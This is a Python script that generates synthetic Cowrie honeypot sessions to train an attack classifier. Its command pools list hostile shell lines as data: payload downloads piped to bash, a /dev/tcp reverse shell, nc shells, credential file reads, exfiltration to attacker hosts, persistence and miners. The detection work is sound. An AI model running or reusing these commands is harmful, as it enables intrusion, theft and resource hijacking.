"""
Synthetic Demonstration Dataset Generator (Separate from Training Pipeline)

Generates realistic synthetic Cowrie session traces across all 10 required
attack categories, passes each simulated session through `FeatureExtractor`,
and exports a clearly marked CSV dataset to `ml_engine/dataset/`.

LIMITATIONS:
This dataset is synthetically generated for demonstration and offline baseline
evaluation when no external labelled Cowrie corpus is supplied. Model metrics
measured on synthetic data reflect simulated session distributions and should
be re-evaluated when deploying against real-world labelled honeypot captures.
"""

from __future__ import annotations

import argparse
import random
from pathlib import Path
from typing import Dict, List, Tuple

import pandas as pd

from backend.feature_extractor import FeatureExtractor
from ml_engine.preprocess import ATTACK_CATEGORIES

COMMAND_POOLS: Dict[str, List[List[str]]] = {
    "Reconnaissance": [
        ["uname -a", "lscpu", "cat /proc/cpuinfo"],
        ["whoami", "id", "hostname", "uptime"],
        ["ps aux", "free -m", "df -h", "ifconfig -a"],
        ["lsb_release -a", "ip addr", "netstat -tulnp"],
        ["uname -m", "cat /proc/meminfo", "lsblk"],
    ],
    "Brute Force": [
        [],
        ["exit"],
        ["whoami", "exit"],
    ],
    "Initial Access": [
        ["cat /etc/issue", "w", "last", "env"],
        ["ssh-keyscan 10.0.0.2", "cat /etc/hosts", "printenv"],
        ["whoami", "cat ~/.ssh/known_hosts", "w"],
        ["sshd -V", "cat /etc/ssh/sshd_config", "last"],
    ],
    "Privilege Escalation": [
        ["sudo -l", "cat /etc/sudoers", "id"],
        ["find / -perm -4000 2>/dev/null", "sudo su -"],
        ["cat /etc/shadow", "getcap -r / 2>/dev/null"],
        ["whoami", "sudo -l", "cat /etc/passwd", "passwd root"],
    ],
    "Tool Transfer": [
        ["cd /tmp && wget http://botnet-payloads.ru/setup.sh"],
        ["curl -s http://pastebin-malware-raw.com/init.sh -o /tmp/init.sh"],
        ["cd /var/tmp && fetch http://evil-c2.ddns.net/agent.bin"],
        ["curl -O http://miner.darknet.org/xmrig.tar.gz", "wget http://example.org/tools.tgz"],
    ],
    "Malware Deployment": [
        ["wget http://botnet-payloads.ru/bot.arm -O /tmp/bot.arm", "chmod +x /tmp/bot.arm", "/tmp/bot.arm"],
        ["chmod 777 /tmp/dropper", "./dropper", "bash -i >& /dev/tcp/194.26.29.112/4444 0>&1"],
        ["curl -s http://pastebin-malware-raw.com/payload.sh | bash", "chmod +x /var/tmp/payload", "/var/tmp/payload"],
        ["mkfifo /tmp/f; nc -e /bin/sh 45.154.255.89 9001"],
    ],
    "Persistence": [
        ["echo '@reboot /tmp/agent' >> /var/spool/cron/crontabs/root", "crontab -l"],
        ["mkdir -p ~/.ssh && echo 'ssh-rsa AAAAB3Nza...' >> ~/.ssh/authorized_keys"],
        ["useradd -m -s /bin/bash svcbackup", "usermod -aG sudo svcbackup"],
        ["echo '/usr/local/bin/daemon &' >> ~/.bashrc", "systemctl enable sshd"],
    ],
    "Resource Hijacking": [
        ["./xmrig -o pool.minexmr.com:443 -u 48edfHu7 --donate-level 1"],
        ["killall -9 kworkerds minerd xmrig", "nohup ./minerd -a cryptonight -o stratum+tcp://xmr-eu.nanopool.org:14444 &"],
        ["nice -n -20 ./cpuminer -o stratum+tcp://supportxmr.com:3333"],
        ["curl -O http://miner.darknet.org/xmrig_setup.sh", "./xmrig --threads=4 -o monerohash.com:5555"],
    ],
    "Data Exfiltration": [
        ["tar -czf /tmp/loot.tar.gz /etc/passwd /root/.ssh", "curl -F file=@/tmp/loot.tar.gz http://185.220.101.5/upload"],
        ["mysqldump -u root --all-databases > /tmp/db.sql", "gzip /tmp/db.sql", "scp /tmp/db.sql.gz attacker@45.154.255.89:/loot/"],
        ["cat /root/.ssh/id_rsa", "base64 /app/.env", "curl -X POST --data @/tmp/keys.b64 http://evil-c2.ddns.net/exfil"],
        ["zip -r /tmp/backup.zip /home /etc/shadow", "rsync -az /tmp/backup.zip root@194.26.29.112:/tmp/"],
    ],
    "Benign or Unknown Activity": [
        ["ls", "pwd", "date", "exit"],
        ["cd /home", "ls -la", "clear"],
        ["echo hello", "cal", "help", "logout"],
        ["ls", "cd /var", "pwd"],
        ["man ls", "date"],
    ],
}

NOISE_COMMANDS = ["ls", "pwd", "clear", "date"]


def simulate_session_sample(
    category: str,
    rng: random.Random,
    extractor: FeatureExtractor,
) -> Dict[str, float | str]:
    """Simulates a realistic Cowrie session for `category` with multi-stage overlap."""
    base_seq = list(rng.choice(COMMAND_POOLS[category]))

    # Inject realistic multi-stage attacker overlap across tactics
    if category != "Brute Force" and rng.random() < 0.45:
        base_seq.insert(0, rng.choice(NOISE_COMMANDS))
    if category in ("Tool Transfer", "Malware Deployment", "Resource Hijacking", "Persistence") and rng.random() < 0.35:
        base_seq.append(rng.choice(["ps aux", "top", "ls -la /tmp", "whoami", "uname -a"]))
    if category in ("Malware Deployment", "Resource Hijacking") and rng.random() < 0.25:
        # Realistic overlap between Tool Transfer / Malware Deployment / Resource Hijacking
        base_seq.insert(0, "wget http://example.org/agent.sh")
    if category == "Initial Access" and rng.random() < 0.25:
        base_seq.append(rng.choice(["uname -a", "id", "ls -la"]))
    if category == "Privilege Escalation" and rng.random() < 0.20:
        base_seq.append(rng.choice(["ls -la /etc", "cat /etc/issue"]))
    if category == "Data Exfiltration" and rng.random() < 0.20:
        base_seq.insert(0, rng.choice(["id", "ls -la /home"]))

    # Borderline / noisy sessions (5% label ambiguity simulating real telemetry uncertainty)
    if rng.random() < 0.05:
        alt_cat = rng.choice(["Reconnaissance", "Initial Access", "Tool Transfer", "Benign or Unknown Activity"])
        base_seq = list(rng.choice(COMMAND_POOLS[alt_cat]))

    if category == "Brute Force":
        failed_logins = rng.randint(4, 60)
        success_logins = 1 if rng.random() < 0.25 else 0
        unique_usernames = rng.randint(2, 12)
        duration = round(rng.uniform(3.0, 45.0), 2)
    elif category == "Initial Access":
        failed_logins = rng.randint(1, 7)
        success_logins = 1
        unique_usernames = rng.randint(1, 4)
        duration = round(rng.uniform(4.0, 35.0), 2)
    elif category == "Benign or Unknown Activity":
        failed_logins = rng.randint(0, 2)
        success_logins = 1
        unique_usernames = 1
        duration = round(rng.uniform(2.0, 40.0), 2)
    else:
        failed_logins = rng.randint(0, 5)
        success_logins = 1
        unique_usernames = rng.randint(1, 3)
        duration = round(rng.uniform(6.0, 180.0), 2)

    features = extractor.extract_from_commands(
        commands=base_seq,
        duration_seconds=duration,
        failed_logins=failed_logins,
        success_logins=success_logins,
        unique_usernames=unique_usernames,
        total_events=len(base_seq) + failed_logins + success_logins + 2,
    )
    return {
        **features,
        "label": category,
        "data_source": "synthetic_demo",
    }


def generate_dataset(
    output_path: str | Path = "ml_engine/dataset/synthetic_honeypot_sessions.csv",
    samples_per_class: int = 120,
    seed: int = 42,
) -> Path:
    """Generates a balanced synthetic demonstration CSV dataset."""
    rng = random.Random(seed)
    extractor = FeatureExtractor("qcowrie/data/malicious_domains.txt")
    rows: List[Dict[str, float | str]] = []

    for category in ATTACK_CATEGORIES:
        for _ in range(samples_per_class):
            rows.append(simulate_session_sample(category, rng, extractor))

    rng.shuffle(rows)
    df = pd.DataFrame(rows)
    out = Path(output_path)
    out.parent.mkdir(parents=True, exist_ok=True)
    df.to_csv(out, index=False)
    return out


def main() -> None:
    parser = argparse.ArgumentParser(description="Generate synthetic Cowrie session dataset for ML demo.")
    parser.add_argument(
        "--output",
        type=str,
        default="ml_engine/dataset/synthetic_honeypot_sessions.csv",
        help="Destination CSV path.",
    )
    parser.add_argument("--samples-per-class", type=int, default=120, help="Samples generated per class.")
    parser.add_argument("--seed", type=int, default=42, help="Random seed.")
    args = parser.parse_args()

    out = generate_dataset(args.output, samples_per_class=args.samples_per_class, seed=args.seed)
    print(f"Generated synthetic demonstration dataset at {out} ({args.samples_per_class * len(ATTACK_CATEGORIES)} rows).")


if __name__ == "__main__":
    main()
